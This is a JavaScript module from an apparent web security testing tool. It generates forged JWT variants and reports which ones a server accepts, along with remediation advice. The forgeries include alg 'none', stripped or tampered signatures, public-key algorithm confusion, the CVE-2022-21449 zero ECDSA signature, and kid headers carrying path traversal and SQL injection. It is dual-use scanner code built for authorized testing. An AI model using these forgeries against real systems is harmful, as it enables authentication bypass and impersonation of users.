// The versions of a token the JWT page sends to a server to see which ones it accepts, and what
// an accepted one means. Everything is built here with WebCrypto; authtest.rs only sends and
// compares. No DOM in this file.
import { decodeJwt } from './tokens.js';
import { signWith, publicJwk, generateJwk, toPem, toPkcs1Pem, describe, strToB64u } from './jwtkeys.js';

const JWT_G = /eyJ[A-Za-z0-9_-]{6,}\.(?:eyJ|e30)[A-Za-z0-9_-]*\.[A-Za-z0-9_-]*/g;
/** Every different JWT in a message, in order. */
export const findJwts = (text) => [...new Set(String(text || '').match(JWT_G) || [])];

export const enc = (o) => strToB64u(typeof o === 'string' ? o : JSON.stringify(o));
const rawKey = (text) => ({ type: 'password', password: { password: text } });
const zeros = (n) => 'A'.repeat(Math.ceil((n * 8) / 6)); // base64url of n zero bytes

/** The request with one token swapped for another, everywhere it occurs. */
export const placeToken = (request, token, next) => request.split(token).join(next);

/** The request without the token: its header, cookie or parameter is taken out. */
export function withoutToken(request, token) {
  const at = request.search(/\r?\n\r?\n/);
  const head = at < 0 ? request : request.slice(0, at);
  const rest = at < 0 ? '' : request.slice(at);
  const lines = head.split(/\r?\n/);
  const out = [];
  lines.forEach((l, i) => {
    if (!l.includes(token)) return out.push(l);
    if (i === 0) {
      const [m, url, ...v] = l.split(' ');
      const [path, q] = [url.split('?')[0], url.includes('?') ? url.slice(url.indexOf('?') + 1) : ''];
      const keep = q.split('&').filter((p) => p && !p.includes(token)).join('&');
      return out.push([m, (keep ? `${path}?${keep}` : path).split(token).join(''), ...v].join(' '));
    }
    if (/^cookie:/i.test(l)) {
      const keep = l.slice(7).split(';').map((c) => c.trim()).filter((c) => c && !c.includes(token));
      if (keep.length) out.push(`Cookie: ${keep.join('; ')}`);
      return undefined;
    }
    return undefined; // Authorization: Bearer …, X-Access-Token: …
  });
  return out.join('\n') + rest.split(token).join('');
}

export const GROUPS = [
  ['signature', 'Signature', 'Is the signature checked at all?'],
  ['none', 'No algorithm', 'alg “none” in four spellings: tokens without a signature'],
  ['keys', 'Wrong keys', 'Empty key, a key inside the token, zero signature, the public key used as a secret'],
  ['kid', 'Key id', 'The “kid” header pointing at an empty file or into a database query'],
  ['remote', 'Key address', 'jku / x5u pointing at your callback address (needs the OOB listener, Settings ▸ OOB)'],
  ['claims', 'Expiry and claims', 'Expired, not valid yet, other issuer, other audience: needs a way to sign, or an old token from this project'],
];

let ownRsa = null; // one fresh key per session is enough for "a key inside the token"
const testKey = async () => (ownRsa ||= { type: 'RSA', jwk: await generateJwk('RSA', 2048) });

/**
 * ctx: { groups:Set, secret:{secret,encoding}|null, signKey:key|null, serverKeys:[key], oldTokens:[string], oob:()=>Promise<string|null> }
 * → [{ id, group, name, note, token }] or { …, skip: 'why it was not possible' }
 */
export async function buildVariants(token, ctx) {
  const d = decodeJwt(token);
  if (!d || !d.header || !d.payload) throw new Error('This is not a readable JWT');
  const [h0, p0, s0 = ''] = token.split('.');
  const H = d.header;
  const P = d.payload;
  const alg = String(H.alg || '');
  const out = [];
  const G = Object.fromEntries(GROUPS.map(([k, label]) => [k, label]));
  const on = (g) => ctx.groups.has(g);
  const add = (group, id, name, note, tok) => out.push({ id, group: G[group], name, note, token: tok });
  const skip = (group, id, name, why) => out.push({ id, group: G[group], name, note: '', skip: why });
  const hs = async (header, payload, key, a = 'HS256') => { const si = `${enc(header)}.${typeof payload === 'string' ? payload : enc(payload)}`; return `${si}.${await signWith(key, a, si)}`; };
  // one harmless extra claim: shows that changed contents are accepted, without becoming someone else
  const changed = enc({ ...P, belchy_test: 1 });

  if (on('signature')) {
    if (s0) {
      const i = Math.floor(s0.length / 2);
      add('signature', 'sig-changed', 'Signature changed', 'One character of the signature is different', `${h0}.${p0}.${s0.slice(0, i)}${s0[i] === 'A' ? 'B' : 'A'}${s0.slice(i + 1)}`);
    }
    add('signature', 'claim-changed', 'Contents changed, old signature', 'An extra claim (belchy_test) with the original signature', `${h0}.${changed}.${s0}`);
    add('signature', 'sig-removed', 'Signature removed', 'Nothing after the last dot; the algorithm stays', `${h0}.${p0}.`);
    add('signature', 'sig-cut', 'Signature and last dot removed', 'Only the header and the contents', `${h0}.${p0}`);
  }
  if (on('none')) {
    for (const a of ['none', 'None', 'NONE', 'nOnE']) add('none', `none-${a}`, `alg “${a}”`, 'No signature', `${enc({ ...H, alg: a })}.${p0}.`);
    if (s0) add('none', 'none-sig', 'alg “none”, old signature kept', 'For servers that insist on three parts', `${enc({ ...H, alg: 'none' })}.${p0}.${s0}`);
  }
  if (on('keys')) {
    add('keys', 'key-empty', 'Signed with an empty key', 'HS256 with a key of zero bytes', await hs({ ...H, alg: 'HS256' }, p0, rawKey('')));
    const es = { ES256: 64, ES384: 96, ES512: 132 };
    const ea = es[alg] ? alg : 'ES256';
    add('keys', 'key-zero', `${ea} with a zero signature`, 'CVE-2022-21449 (Java 15 to 18)', `${enc({ ...H, alg: ea })}.${p0}.${zeros(es[ea])}`);
    const own = await testKey();
    const oh = { ...H, alg: 'RS256', kid: own.jwk.kid, jwk: publicJwk(own.jwk) };
    const si = `${enc(oh)}.${p0}`;
    add('keys', 'key-jwk', 'Signed with a key inside the token', 'A new RSA key, its public half in the “jwk” header', `${si}.${await signWith(own, 'RS256', si)}`);
    if (/^HS/.test(alg)) {
      if (ctx.secret) {
        const k = secretKey(ctx.secret);
        add('keys', 'key-known', 'Signed with the secret Belchy found', `Changed contents, signed with ${ctx.secret.secret ? `“${ctx.secret.secret}”` : 'an empty secret'}`, await hs(H, changed, k, alg));
      } else skip('keys', 'key-known', 'Signed with a known secret', 'The secret is not one Belchy knows. Search a wordlist on the Token tab.');
    } else {
      const pubs = ctx.serverKeys.filter((k) => describe(k).confusion);
      if (!pubs.length) skip('keys', 'key-confusion', 'Public key used as the secret', 'Needs the server’s public key: press “Get the server’s keys”, or add it on the Keys tab.');
      let n = 0;
      for (const k of pubs.slice(0, 4)) {
        const name = String(k.kid || '').slice(0, 18) || describe(k).label;
        const forms = [['x509', 'PEM', await toPem(k)]];
        if (k.jwk.kty === 'RSA') forms.push(['pkcs1', 'PKCS#1 PEM', await toPkcs1Pem(k)]);
        for (const [f, label, pem] of forms) {
          for (const [nl, text] of [['', pem], [' without the last line end', pem.replace(/\n$/, '')]]) {
            add('keys', `key-confusion-${n++}`, `Public key used as the secret (${label}${nl})`, `HS256 signed with the text of the public key ${name}`, await hs({ ...H, alg: 'HS256' }, p0, rawKey(text)));
          }
        }
      }
    }
  }
  if (on('kid')) {
    if (H.kid == null) skip('kid', 'kid-file', 'Key id attacks', 'This token has no “kid” header.');
    else {
      const up = '../'.repeat(8);
      add('kid', 'kid-null', 'kid points at an empty file', '/dev/null, signed with an empty key', await hs({ ...H, alg: 'HS256', kid: `${up}dev/null` }, p0, rawKey('')));
      add('kid', 'kid-proc', 'kid points at a file with known text', '/proc/sys/kernel/randomize_va_space holds “2”', await hs({ ...H, alg: 'HS256', kid: `${up}proc/sys/kernel/randomize_va_space` }, p0, rawKey('2\n')));
      for (const [id, q] of [['sq', "'"], ['dq', '"']]) add('kid', `kid-sql-${id}`, `kid with SQL (${q} quotes)`, 'The query returns a key we chose', await hs({ ...H, alg: 'HS256', kid: `x${q} UNION SELECT ${q}belchykey${q}-- -` }, p0, rawKey('belchykey')));
    }
  }
  if (on('remote')) {
    for (const k of ['jku', 'x5u']) {
      const url = ctx.oob ? await ctx.oob() : null;
      if (!url) { skip('remote', `remote-${k}`, 'Key address (jku / x5u)', 'The OOB listener is off (Settings ▸ OOB).'); break; }
      const own = await testKey();
      const si = `${enc({ ...H, alg: 'RS256', kid: own.jwk.kid, [k]: `${url}/${k === 'jku' ? 'jwks.json' : 'cert.pem'}` })}.${p0}`;
      out.push({ id: `remote-${k}`, group: G.remote, name: `${k} points at your callback address`, note: 'Refused is normal here: what counts is whether the server fetches the address', token: `${si}.${await signWith(own, 'RS256', si)}`, oob: url });
    }
  }
  if (on('claims')) {
    const signer = ctx.signKey ? { k: ctx.signKey, how: 'with your saved key' } : ctx.secret && /^HS/.test(alg) ? { k: secretKey(ctx.secret), how: 'with the secret Belchy found' } : null;
    const now = Math.floor(Date.now() / 1000);
    ctx.oldTokens.slice(0, 2).forEach((t, i) => add('claims', `claims-old-${i}`, 'An older token that has expired', 'Seen earlier in this project, with its real signature', t));
    if (!signer) {
      skip('claims', 'claims-sign', 'Expired, not valid yet, other issuer, other audience', 'Belchy can’t sign these without the server’s secret or private key.');
    } else {
      const mk = async (id, name, claims) => { const si = `${h0}.${enc(claims)}`; add('claims', `claims-${id}`, name, `Signed ${signer.how}`, `${si}.${await signWith(signer.k, alg, si)}`); };
      const { exp, ...noExp } = P;
      const back = { ...P, exp: now - 3600 };
      for (const k of ['iat', 'nbf', 'auth_time']) if (typeof back[k] === 'number') back[k] = Math.min(back[k], now - 7200);
      await mk('expired', 'Expired an hour ago', back);
      if (exp != null) await mk('noexp', 'Expiry removed', noExp);
      await mk('nbf', 'Not valid before tomorrow', { ...P, nbf: now + 86400 });
      if (P.iss != null) await mk('iss', 'Other issuer', { ...P, iss: 'https://issuer.invalid' });
      if (P.aud != null) await mk('aud', 'Other audience', { ...P, aud: 'some-other-app' });
    }
  }
  return out;
}

export const secretKey = (f) => (f.encoding === 'base64'
  ? { type: 'oct', jwk: { kty: 'oct', k: f.secret.replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '') } }
  : rawKey(f.secret));

/** What the accepted versions mean, worst first: [{ sev, title, detail, fix, rows:[ids] }]. */
export function conclusions(rows) {
  const ok = (re) => rows.filter((r) => r.verdict === 'accepted' && re.test(r.id));
  const out = [];
  const put = (list, sev, title, detail, fix) => { if (list.length) out.push({ sev, title, detail, fix, rows: list.map((r) => r.id) }); };
  const VERIFY = 'Verify every token with one fixed algorithm and key on the server, and refuse the token when that fails.';

  const unsigned = ok(/^(sig-changed|claim-changed)$/);
  if (unsigned.length) {
    put([...unsigned, ...ok(/^(sig-|none-|key-|kid-)/).filter((r) => !unsigned.includes(r))], 'critical', 'JWT signature is not checked', 'The server accepts a token whose signature does not match. Anyone can write their own token and become any user.', VERIFY);
  } else {
    put(ok(/^none-/), 'critical', 'Unsigned JWT accepted (alg “none”)', 'A token without a signature is accepted when its header says that no algorithm is used. Anyone can write their own token and become any user.', 'Only allow the algorithm you use; never take it from the token.');
    put(ok(/^sig-(removed|cut)$/), 'critical', 'JWT accepted without its signature', 'The server accepts the token after its signature was removed. Anyone can write their own token and become any user.', VERIFY);
    put(ok(/^key-known$/), 'critical', 'JWT signed with a guessable secret', 'The signing secret is a well-known value. A token with changed contents, signed with it, is accepted: anyone can become any user.', 'Replace the secret with at least 32 random bytes, and end the sessions made with the old one.');
    put(ok(/^key-jwk$/), 'critical', 'JWT accepted with a key from its own header', 'The server checks the signature with the public key found inside the token (“jwk”), so anyone can sign tokens with their own key.', 'Ignore “jwk”, “jku” and “x5u” in the header; use your own list of keys.');
    put(ok(/^key-confusion/), 'critical', 'JWT algorithm confusion (public key used as a secret)', 'A token signed with HS256 and the server’s public key is accepted. The public key is public, so anyone can sign tokens.', 'Fix the expected algorithm on the server and don’t use one key for two kinds of algorithm.');
    put(ok(/^key-zero$/), 'critical', 'JWT accepted with a zero ECDSA signature (CVE-2022-21449)', 'A signature made only of zeros is accepted, so anyone can write their own token.', 'Update Java (17.0.3, 18.0.1 or newer).');
    put(ok(/^key-empty$/), 'critical', 'JWT signed with an empty key accepted', 'The server accepts HS256 tokens signed with a key of zero bytes.', 'Refuse to start without a signing key, and fix the expected algorithm.');
    put(ok(/^kid-(null|proc)$/), 'critical', 'JWT key id (“kid”) reads files on the server', 'The “kid” header is used as a file path. Pointed at a file with known contents, it lets anyone sign tokens.', 'Look “kid” up in a fixed list of keys; never use it as a path.');
    put(ok(/^kid-sql/), 'critical', 'SQL injection in the JWT key id (“kid”)', 'The “kid” header is put into a database query, which can return a key the attacker chose.', 'Use a prepared statement, or a fixed list of keys.');
  }
  const called = rows.filter((r) => r.called);
  put(called, 'high', 'Server fetches keys from an address in the JWT', 'The server requested the address given in the token header (“jku” or “x5u”). It can be made to send requests, and may trust keys an attacker hosts.', 'Ignore “jku” and “x5u”, or allow only your own key address.');
  put(ok(/^claims-(expired|old)/), 'medium', 'Expired JWT accepted', 'The server still accepts a token after its “exp” time. A stolen token keeps working.', 'Check “exp” on every request.');
  put(ok(/^claims-noexp$/), 'low', 'JWT accepted without an expiry', 'A token with no “exp” is accepted, so it would work forever.', 'Require “exp”.');
  put(ok(/^claims-nbf$/), 'low', 'JWT accepted before it is valid', 'The “nbf” time is not checked.', 'Check “nbf”.');
  put(ok(/^claims-iss$/), 'low', 'JWT issuer is not checked', 'A token from another issuer is accepted when it is signed with the same key.', 'Compare “iss” with the issuer you expect.');
  put(ok(/^claims-aud$/), 'medium', 'JWT audience is not checked', 'A token made for another application is accepted when it is signed with the same key.', 'Compare “aud” with this application.');
  return out;
}
